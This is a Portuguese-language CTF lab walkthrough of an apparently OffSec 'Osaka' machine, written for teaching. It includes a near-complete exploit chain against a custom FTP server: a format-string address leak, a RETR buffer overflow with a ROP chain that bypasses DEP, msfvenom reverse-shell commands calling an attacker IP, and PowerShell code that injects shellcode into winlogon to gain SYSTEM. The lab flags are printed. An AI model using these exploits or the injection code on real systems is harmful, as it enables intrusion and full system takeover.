---
tags: [pentest, ctf, writeup, offsec, ftp]
alvo: "192.168.241.20"
hostname: "osaka"
plataforma: "OffSec Proving Ground Practice"
servico: "FTP customizado (Simple FTP Server) — buffer overflow + ROP DEP bypass"
cve: ""
nivel: "Hard"
status: "rooted"
data: "2026-09-11"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Osaka (192.168.241.20)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `exploit_osaka_v4.py` (exploit inicial, shell como wilson), `exploit_inject.py` (exploit completo com injeção em winlogon), `sc_raw.bin` (shellcode x86 porta 4455), `sc2_x64.bin` (shellcode x64 porta 4456).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração do Serviço FTP](#fase-2--enumeração-do-serviço-ftp)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → porta 21 FTP aberta (Windows)
  → Enum FTP (admin/admin) → comando DEBUG com format string → vazamento do base address de ftp.exe
    → RETR buffer overflow (offset 272) + ROP VirtualAlloc (DEP bypass) + shellcode x86
      → shell como osaka\wilson (SeDebugPrivilege habilitado)
        → SysNative PowerShell 64-bit → WriteProcessMemory + QueueUserAPC em winlogon.exe
          → shellcode x64 executado como NT AUTHORITY\SYSTEM
```

**Resumo executivo:** A máquina expõe um servidor FTP customizado em Windows (32-bit) vulnerável a buffer overflow no comando `RETR`. Um comando proprietário `DEBUG` vaza o endereço base do processo via format string, permitindo bypassar o ASLR. O DEP é contornado com uma ROP chain que chama `VirtualAlloc` (técnica PUSHAD). O foothold resulta em shell como `osaka\wilson`, usuário com `SeDebugPrivilege` ativo mas sem `SeImpersonatePrivilege`. A escalação exige injeção de shellcode x64 no processo `winlogon.exe` usando `WriteProcessMemory` + `QueueUserAPC` via PowerShell 64-bit acessado por `C:\Windows\SysNative\`.

---

## Como pensar neste alvo

- **Observação inicial:** Só porta 21 aberta. Servidor FTP customizado ("Simple FTP Server") — não é IIS FTP nem vsftpd, portanto o comportamento pode ser não-padrão.
- **Restrição:** ASLR e DEP ativos no binário Windows. Sem acesso web, sem SMB externo funcional, sem certutil (bloqueado), downloads HTTP bloqueados por AV — tudo tem que ser feito in-memory via shell.
- **Pergunta ofensiva:** "O servidor FTP tem comandos não-documentados que possam vazar informação?" → `DEBUG` retorna endereços da stack do processo.
- **Hipótese:** O leak + buffer overflow no `RETR` permite ROP chain para bypassar DEP e executar shellcode arbitrário.
- **Teste → resultado:** Confirmado. Offset 272 bytes para EIP, ROP VirtualAlloc funciona, shellcode raw (com null bytes) é aceito pela função de cópia do servidor.

---

## Conceitos para iniciante total

### Buffer Overflow em Stack (Windows x86)

- **O que é:** Quando um programa copia dados para um buffer de tamanho fixo sem checar o limite, bytes extras sobrescrevem a stack — incluindo o endereço de retorno (EIP), que controla o próximo ponto de execução.
- **Por que o bug existe:** O servidor usa uma função de cópia própria (não `strcpy`) que não limita o tamanho do argumento do comando `RETR`.
- **Efeito prático:** Com 272 bytes de padding, o byte 273–276 sobrescreve EIP. O atacante define o que será executado a seguir.
- **Analogia:** É como preencher um formulário com campos de 10 letras, mas escrever 300 — o excesso "vaza" para o campo seguinte e muda o que o sistema vai fazer.

### ASLR (Address Space Layout Randomization)

- **O que é:** Proteção que randomiza os endereços de memória do processo a cada execução — o código está sempre em posições diferentes, então o atacante não pode hardcodar um endereço de retorno.
- **Por que pode ser contornado aqui:** O comando `DEBUG` da aplicação faz um `printf`-style leak de valores da stack via format string. Um desses valores é um ponteiro dentro de `ftp.exe`. Calculando `leak - 0x10f0`, obtemos o base address do módulo.
- **Efeito prático:** Com o base conhecido em runtime, todos os gadgets ROP podem ser calculados como `base + offset_fixo`.

### DEP (Data Execution Prevention) + ROP Chain

- **O que é:** DEP impede a execução de código em regiões de memória marcadas apenas como dados (como a stack). Mesmo que escrevamos shellcode na stack, o CPU recusa executá-lo.
- **Por que pode ser contornado:** A técnica ROP (Return-Oriented Programming) encadeia pequenos trechos de código já existentes e executáveis no binário ("gadgets") terminados em `RET`. Em vez de executar shellcode diretamente, a ROP chain monta os argumentos para `VirtualAlloc`, que aloca nova memória com permissão `RWX` (leitura+escrita+execução).
- **Técnica PUSHAD:** Após configurar os registradores com os valores corretos via gadgets POP, um `PUSHAD` empurra todos eles na stack. O próximo gadget `JMP ESP` salta para cima dessa região — que contém o shellcode — agora executável graças ao `VirtualAlloc`.
- **Analogia:** DEP é um segurança que impede executar código fora da área autorizada. ROP usa o código já autorizado para pedir permissão de entrar em uma nova área, e então executa o código lá.

### SeDebugPrivilege + Injeção de Processo

- **O que é:** `SeDebugPrivilege` é um privilégio Windows que permite abrir qualquer processo — mesmo os do SISTEMA — com acesso total via `OpenProcess`. Normalmente só administradores têm esse privilégio.
- **Por que é poderoso:** Com `OpenProcess` + `VirtualAllocEx` + `WriteProcessMemory`, podemos escrever shellcode na memória de um processo SYSTEM (como `winlogon.exe`). Com `QueueUserAPC`, podemos fazer uma thread desse processo executar nosso shellcode da próxima vez que entrar em espera "alertável".
- **Por que precisamos de x64:** `winlogon.exe` é um processo 64-bit. Shellcode x86 não executa em processo x64. A solução é usar `C:\Windows\SysNative\` — um alias que, visto de processos 32-bit, aponta para o `System32` real (64-bit), dando acesso ao PowerShell 64-bit.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.241.20` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.167` |
| Hostname | `osaka` (sem necessidade de entrada em `/etc/hosts`) |
| OS do alvo | Windows Server 2019 (10.0.17763.4252) x64 |
| Ferramentas usadas | `nmap`, `msfvenom`, `python3`, `nc` |
| Wordlists | N/A |

> ⚠️ Os valores reais de IP aparecem nos comandos abaixo conforme usados durante a exploração.

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** Identificar quais serviços estão expostos na máquina.

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.241.20
```

**Como o comando foi montado:**

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Windows frequentemente bloqueia ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
PORT   STATE SERVICE
21/tcp open  ftp
```

**O que observar:** Apenas a porta 21 (FTP) aberta. Sem 80 (HTTP), sem 445 (SMB externo), sem 22 (SSH). Toda a exploração passa pelo FTP.

**Decisão tomada:** Scan detalhado na porta 21.

### Etapa 2 — Versões e scripts na porta 21

```bash
nmap -p21 -sC -sV -oN /tmp/nmap_osaka.txt 192.168.241.20
```

**Saída obtida:**

```
PORT   STATE SERVICE VERSION
21/tcp open  ftp
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_Can't get directory listing: TIMEOUT
| banner: 220 Welcome to Simple FTP Server
```

**O que observar:**
- Banner: `220 Welcome to Simple FTP Server` — servidor FTP **customizado**, não um produto comercial. Pode ter comandos próprios e vulnerabilidades únicas.
- Login anônimo habilitado segundo o NSE, mas na prática o acesso funcional é com `admin/admin`.

**Decisão tomada:** Enumerar o servidor FTP manualmente para descobrir comandos disponíveis.

---

## Fase 2 — Enumeração do Serviço FTP

**Hipótese/Objetivo:** Identificar comandos não-padrão e comportamento do servidor.

**Verificação de acesso:**

```bash
ftp 192.168.241.20
# USER admin
# PASS admin
# → 230 User logged in
```

**Descoberta do comando DEBUG (format string leak):**

```bash
nc -nv 192.168.241.20 21
# USER admin
# PASS admin
# DEBUG %x|%x|%x|%x|%x|%x|%x|%x|%x|%x|
```

**Saída obtida:**

```
200 DEBUG ba10f0|15d46b8|15d4438|0|12fe5f4|55424544|...
```

**O que observar:**
- O primeiro valor hexadecimal (`ba10f0`) é um ponteiro **dentro do módulo `ftp.exe`**.
- Com análise estática do binário (PE): o RVA desse ponteiro é `0x10f0`.
- Portanto: `base_address = leaked_value - 0x10f0`.
- Neste caso: `0xba10f0 - 0x10f0 = 0xba0000`.

**Mapeamento de gadgets ROP (análise offline do ftp.exe):**

| Gadget | RVA (offset) | Função |
|---|---|---|
| `POP EBP; RET` | `0xe145` | Ajuste de pilha (skip) |
| `POP EBX; RET` | `0x1d5a9` | EBX = dwSize (1) |
| `POP EDX; RET` | `0x1bd7e` | EDX = flAllocationType (0x1000) |
| `POP ECX; RET` | `0x11a2b` | ECX = flProtect (0x40 = RWX) |
| `POP EDI; RET` | `0x4667` | EDI = ROP NOP |
| `RETN` | `0x4682` | ROP NOP |
| `POP ESI; RET` | `0x1dff` | ESI = JMP [EAX] |
| `JMP [EAX]` | `0x14adb` | Desvio via IAT |
| `POP EAX; RET` | `0x1d2bf` | EAX = ptr IAT VirtualAlloc |
| IAT VirtualAlloc | `0x1e008` | Ponteiro para VirtualAlloc |
| `PUSHAD; RET` | `0x10d6` | Chama VirtualAlloc com registradores |
| `JMP ESP` | `0x10da` | Salta para shellcode na área RWX |

**Decisão tomada:** Construir exploit com offset 272, ROP chain acima, shellcode raw (sem encoder — função de cópia do servidor aceita null bytes).

---

## Fase 3 — Exploração / Foothold

### Estrutura do exploit

O exploit (`Artefatos/exploit_inject.py`) realiza tudo em um único script Python:

1. **Inicia listener** na porta 4455 (thread daemon)
2. **Conecta ao FTP** com retry (serviço é single-threaded e às vezes precisa aguardar reinicialização)
3. **Vaza o base address** via `DEBUG %x|...`
4. **Calcula endereços** de todos os gadgets ROP em runtime
5. **Envia payload** via `RETR`
6. **Recebe shell** como `osaka\wilson`

**Shellcode gerado:**

```bash
msfvenom -a x86 --platform windows -p windows/shell_reverse_tcp \
  LHOST=192.168.45.167 LPORT=4455 -f raw -o /tmp/sc_raw.bin
# Payload size: 324 bytes (sem encoder, null bytes aceitos)
```

**Layout do buffer (1000 bytes total):**

```
[A × 272]           ← padding até EIP
[ROP chain × 64]    ← 16 gadgets × 4 bytes
[NOP × 10]          ← sled de segurança
[shellcode × 324]   ← windows/shell_reverse_tcp
[B × padding]       ← preenche até 1000 bytes
[\n]                ← terminador do comando RETR
```

**Trecho central do exploit Python:**

```python
from struct import pack

DIST_LEAK = 0x10f0

b = leaked_value - DIST_LEAK   # base address em runtime

rop = [
    0xe145 + b,   # POP EBP; RET   (skip)
    0xe145 + b,   # EBP filler
    0x1d5a9 + b,  # POP EBX; RET
    0x1,          # EBX = 1 (dwSize mínimo)
    0x1bd7e + b,  # POP EDX; RET
    0x1000,       # EDX = 0x1000 (MEM_COMMIT)
    0x11a2b + b,  # POP ECX; RET
    0x40,         # ECX = 0x40 (PAGE_EXECUTE_READWRITE)
    0x4667 + b,   # POP EDI; RET
    0x4682 + b,   # RETN (ROP NOP)
    0x1dff + b,   # POP ESI; RET
    0x14adb + b,  # JMP [EAX]
    0x1d2bf + b,  # POP EAX; RET
    0x1e008 + b,  # IAT ptr → VirtualAlloc
    0x10d6 + b,   # PUSHAD; RET   ← chama VirtualAlloc
    0x10da + b,   # JMP ESP        ← salta para shellcode
]
rop_bytes = b''.join(pack('<I', g) for g in rop)

buf  = b'A' * 272
buf += rop_bytes
buf += b'\x90' * 10
buf += sc          # shellcode raw
buf += b'B' * (1000 - len(buf))

s.send(b'RETR ' + buf + b'\n')
```

**Saída obtida:**

```
[*] Banner ok
[*] Base: 0xba0000
[*] Sending RETR 1000b

[+] SHELL from 192.168.241.20!
Microsoft Windows [Version 10.0.17763.4252]
C:\dev> whoami
osaka\wilson
```

**Decisão tomada:** Shell obtido como `osaka\wilson` → enumerar privilégios e buscar vetor de escalação.

---

## Fase 4 — Pós-exploração

**Reconhecimento imediato:**

```
C:\dev> whoami /priv

PRIVILEGES INFORMATION
----------------------
Privilege Name                  Description                          State
=============================== ==================================== ========
SeLoadDriverPrivilege           Load and unload device drivers       Disabled
SeDebugPrivilege                Debug programs                       Enabled
SeChangeNotifyPrivilege         Bypass traverse checking             Enabled
SeTrustedCredManAccessPrivilege Access Credential Manager as trusted Disabled
SeIncreaseWorkingSetPrivilege   Increase a process working set       Disabled
```

**Flag de usuário:**

```
C:\dev> type C:\Users\Wilson\Desktop\local.txt
8fb8d7cbc16305b6ab7e10634e3b733b
```

**Análise dos privilégios:**

| Privilégio | Estado | Impacto |
|---|---|---|
| `SeDebugPrivilege` | **Enabled** | Permite `OpenProcess` em qualquer processo, incluindo SYSTEM |
| `SeImpersonatePrivilege` | **Ausente** | Bloqueia `ImpersonateLoggedOnUser` e `CreateProcessWithTokenW` |
| `SeAssignPrimaryTokenPrivilege` | **Ausente** | Bloqueia substituição de token primário |

**Conclusão:** O caminho clássico de token duplication (`CreateProcessWithTokenW`) não funciona sem `SeImpersonatePrivilege`. A rota viável é **injeção direta de shellcode** em processo SYSTEM usando `SeDebugPrivilege`.

---

## Fase 5 — Escalação de Privilégios

### Identificação do vetor

Com `SeDebugPrivilege`, podemos:
- `OpenProcess(PROCESS_ALL_ACCESS, winlogon.exe)` → handle com acesso total
- `VirtualAllocEx` → alocar memória executável no espaço de `winlogon`
- `WriteProcessMemory` → escrever shellcode x64
- `QueueUserAPC` → enfileirar execução nas threads do processo (executada quando a thread entra em espera alertável)

**Problema:** Estamos em processo 32-bit (FTP server x86). `winlogon.exe` é 64-bit. Precisamos de PowerShell 64-bit para criar os handles corretamente e injetar shellcode x64.

**Solução:** `C:\Windows\SysNative\` — quando acessado de um processo 32-bit (WOW64), este alias aponta para o `System32` real (64-bit), dando acesso ao PowerShell nativo 64-bit.

### Execução

**Shellcode x64 gerado:**

```bash
msfvenom -a x64 --platform windows -p windows/x64/shell_reverse_tcp \
  LHOST=192.168.45.167 LPORT=4456 -f raw -o /tmp/sc2_x64.bin
# Payload size: 460 bytes
```

**Injeção via PowerShell 64-bit (trecho do script):**

```powershell
# Executado via: C:\Windows\SysNative\WindowsPowerShell\v1.0\powershell.exe -ep bypass -enc <b64>

$sc = [Convert]::FromBase64String("<shellcode_x64_em_base64>")
$pid2 = (Get-Process winlogon)[0].Id

Add-Type -TypeDefinition @'
using System; using System.Runtime.InteropServices;
public class Inj64 {
    [DllImport("kernel32")] public static extern IntPtr OpenProcess(uint a, bool b, int c);
    [DllImport("kernel32")] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);
    [DllImport("kernel32")] public static extern bool WriteProcessMemory(IntPtr h, IntPtr a, byte[] b, uint s, out IntPtr n);
    [DllImport("kernel32")] public static extern IntPtr OpenThread(uint a, bool b, uint c);
    [DllImport("kernel32")] public static extern bool QueueUserAPC(IntPtr fn, IntPtr th, IntPtr arg);
}
'@ -ErrorAction SilentlyContinue

$hp  = [Inj64]::OpenProcess(0x1FFFFF, $false, $pid2)
$mem = [Inj64]::VirtualAllocEx($hp, [IntPtr]::Zero, [uint32]$sc.Length, [uint32]0x3000, [uint32]0x40)
[IntPtr]$n = [IntPtr]::Zero
[Inj64]::WriteProcessMemory($hp, $mem, $sc, [uint32]$sc.Length, [ref]$n) | Out-Null

# QueueUserAPC em todas as threads de winlogon
foreach ($thr in (Get-Process winlogon)[0].Threads) {
    $hth = [Inj64]::OpenThread(0x1FFFFF, $false, [uint32]$thr.Id)
    if ($hth -ne 0) {
        [Inj64]::QueueUserAPC($mem, $hth, [IntPtr]::Zero) | Out-Null
    }
}
```

**Saída do diagnóstico:**

```
hp:2096
mem:2822691291136     ← endereço 64-bit válido no espaço de winlogon
wrote:460
CRT th:2036 err:0     ← CreateRemoteThread também funcionou via SysNative
APC tid:560 hth:2220 q:True
APC tid:940 hth:2228 q:True
APC tid:2620 hth:2076 q:True
```

**Shell SYSTEM recebido:**

```
[+] SYSTEM SHELL from 192.168.241.20!

C:\Windows\system32> whoami
nt authority\system
```

**Flag de root:**

```
C:\Windows\system32> type C:\Users\Administrator\Desktop\proof.txt
cb4bea49f90d5bd27e2740d557f7c952
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `BrokenPipeError: [Errno 32] Broken pipe` no send do RETR | FTP single-threaded + tempo de idle (recv loop com 2.5s) fazia servidor fechar a conexão | Reduzir `time.sleep` do DEBUG para 0.8s e settimeout para 1s |
| `Connection reset by peer` ao conectar | Servidor reiniciando após exploit anterior | Implementar loop de retry com 10 tentativas e sleep 2s entre elas |
| `[System.Convert]::FromHexString` não encontrado | Método .NET 5+ — Windows usa .NET Framework 4.x | Substituir por `[Convert]::FromBase64String` |
| `Unexpected token '0x3000u'` no PowerShell | PS não aceita sufixos literais uint (`u`) | Usar cast explícito: `[uint32]0x3000` |
| `CreateProcessWithTokenW` retorna `False` | Wilson não tem `SeImpersonatePrivilege` nem `SeAssignPrimaryTokenPrivilege` | Abandonar token dup — usar injeção direta via `WriteProcessMemory` |
| `CreateRemoteThread` retorna 0 em todos os processos (via PS 32-bit) | Shellcode x86 não executa em processos x64 (winlogon, svchost são 64-bit) | Usar `C:\Windows\SysNative\powershell.exe` (PS 64-bit) + shellcode x64 |
| `ImpersonateLoggedOnUser` retorna `False` | Sem `SeImpersonatePrivilege` | Confirmar via `whoami /priv`; abandonar esta rota |
| certutil download falha (0x8e5e03f9) | HTTP bloqueado / AV interceptando downloads | Tudo inline: shellcode via base64 no próprio script Python |
| `net user hacker /add` via `CreateProcessWithTokenW` retorna False | Mesmo sem `SeImpersonatePrivilege` | Ver item acima |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| **Format string leak (DEBUG)** | Comando `DEBUG` implementa `printf`-style sem sanitizar a entrada do usuário; ponteiros da stack são expostos diretamente na resposta FTP | Remover o comando `DEBUG` da build de produção; nunca expor endereços de memória em respostas de protocolo |
| **Stack buffer overflow (RETR)** | Função de cópia do argumento de `RETR` não limita o tamanho — copia até o terminador `\n` sem verificar o tamanho do buffer de destino | Usar função de cópia com tamanho explícito (`strncpy`, `memcpy_s`); adicionar stack canary (`/GS`) |
| **DEP bypass via ROP/VirtualAlloc** | Binário compilado sem `/DYNAMICBASE` com ASLR real (o leak mitiga o ASLR residual); `VirtualAlloc` acessível via IAT | Compilar com `/HIGHENTROPYVA`; usar `VirtualProtect` em vez de alocar nova área RWX; implementar CFG |
| **Privesc via SeDebugPrivilege** | Conta `wilson` tem `SeDebugPrivilege` ativo sem necessidade funcional | Principle of Least Privilege: remover o privilégio da conta de serviço; executar o serviço FTP como conta sem privilégios especiais |

---

## Glossário

- **`SeDebugPrivilege`** — privilégio Windows que permite abrir qualquer processo com acesso total, incluindo processos SYSTEM.
- **`SeImpersonatePrivilege`** — privilégio que permite impersonar o token de outro processo; necessário para `ImpersonateLoggedOnUser` e `CreateProcessWithTokenW`.
- **ASLR** — Address Space Layout Randomization; randomiza endereços de memória a cada execução para dificultar exploração.
- **DEP** — Data Execution Prevention; impede execução de código em páginas de memória marcadas apenas como dados.
- **ROP** — Return-Oriented Programming; técnica de exploração que encadeia pequenos trechos de código existente ("gadgets") para executar operações arbitrárias sem injetar novo código executável.
- **PUSHAD** — instrução x86 que empurra todos os registradores gerais na stack; usada na técnica de DEP bypass para configurar argumentos de `VirtualAlloc` via registradores.
- **VirtualAlloc** — API Windows que aloca memória com permissões configuráveis, incluindo execução (`PAGE_EXECUTE_READWRITE = 0x40`).
- **IAT** — Import Address Table; tabela de ponteiros para funções de DLLs importadas; usada na ROP chain para chamar `VirtualAlloc`.
- **QueueUserAPC** — API Windows que enfileira uma chamada de procedure assíncrona (APC) em uma thread; a APC é executada quando a thread entra em espera alertável.
- **WOW64** — Windows-on-Windows 64-bit; subsistema que permite executar processos 32-bit em Windows 64-bit.
- **SysNative** — alias de diretório visível apenas por processos 32-bit (WOW64), que aponta para o `System32` real (64-bit); permite acessar binários x64 a partir de um shell 32-bit.
- **Format string leak** — vazamento de memória causado quando dados do usuário são usados diretamente como string de formato em funções como `printf`; `%x` lê valores da stack.
- **RVA** — Relative Virtual Address; endereço relativo à base de um módulo; constante independente de ASLR (a base varia, o RVA não).
- **Reverse shell** — o alvo conecta de volta ao atacante, entregando shell interativo.
- **Single-threaded (FTP)** — o servidor FTP trata uma conexão por vez; nova conexão só é aceita após a atual terminar.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Serviço FTP enumerado manualmente (comandos não-padrão)
- [x] Leak de endereço confirmado antes de construir exploit
- [x] Offset EIP verificado (272 bytes)
- [x] Gadgets ROP validados contra binário real
- [x] Shellcode sem encoder (null bytes aceitos pela função de cópia)
- [x] Retry loop para lidar com servidor single-threaded
- [x] `whoami /priv` como primeiro check pós-shell
- [x] Shellcode x64 para injeção em processo nativo 64-bit
- [x] SysNative PowerShell para acesso 64-bit a partir de shell 32-bit
- [x] Flags lidas diretamente (local.txt e proof.txt)
- [x] Artefatos salvos em `Artefatos/`

---

## Cadeia de exploração resumida

```
nmap -p- → porta 21 (FTP "Simple FTP Server")
  → ftp admin/admin → DEBUG %x|... → leak base address (0xba0000)
    → RETR [A×272] + [ROP VirtualAlloc PUSHAD] + [shellcode x86 raw]
      → shell osaka\wilson (porta 4455)
        → whoami /priv → SeDebugPrivilege: Enabled
          → SysNative PowerShell 64-bit
            → OpenProcess(winlogon) + VirtualAllocEx + WriteProcessMemory(shellcode x64)
              → QueueUserAPC em todas as threads de winlogon
                → NT AUTHORITY\SYSTEM (porta 4456)
                  → proof.txt: cb4bea49f90d5bd27e2740d557f7c952
```
